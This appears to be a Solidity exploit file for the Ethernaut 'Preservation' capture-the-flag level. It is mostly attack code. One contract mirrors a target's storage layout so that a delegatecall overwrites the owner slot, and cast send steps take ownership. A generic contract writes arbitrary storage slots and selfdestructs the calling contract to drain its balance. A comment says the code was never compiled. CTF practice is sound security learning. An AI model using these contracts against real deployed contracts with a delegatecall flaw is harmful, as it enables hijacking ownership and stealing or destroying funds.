// SPDX-License-Identifier: MIT
// delegatecall storage overwrite (Ethernaut Preservation; any 'library with state' or controllable delegate target).
// NOT compiled on the machine that wrote it (no solc there): run `forge build` once before a CTF.
pragma solidity ^0.8.20;

// The layout below MUST mirror the target's layout up to the variable you want to overwrite.
// Preservation: slot0 timeZone1Library, slot1 timeZone2Library, slot2 owner.
//   1. cast send $TARGET 'setFirstTime(uint256)' $(cast to-uint256 <this contract>)   -> slot 0 = this contract
//   2. cast send $TARGET 'setFirstTime(uint256)' $(cast to-uint256 $ME)               -> our setTime runs: owner = me
contract DelegateOverwrite {
    address public slot0;
    address public slot1;
    address public owner;                         // same slot index as the target's owner

    // name + signature = whatever the target delegatecalls
    function setTime(uint256 who) external {
        owner = address(uint160(who));
    }
}

// Generic version when you control which slot matters: write any slot from delegatecalled code.
contract DelegateSstore {
    function write(bytes32 slot, bytes32 value) external {
        assembly {
            sstore(slot, value)
        }
    }

    // delegatecalled selfdestruct destroys the CALLER (pre-Cancun) and always sends its balance
    function kill(address payable to) external {
        selfdestruct(to);
    }
}
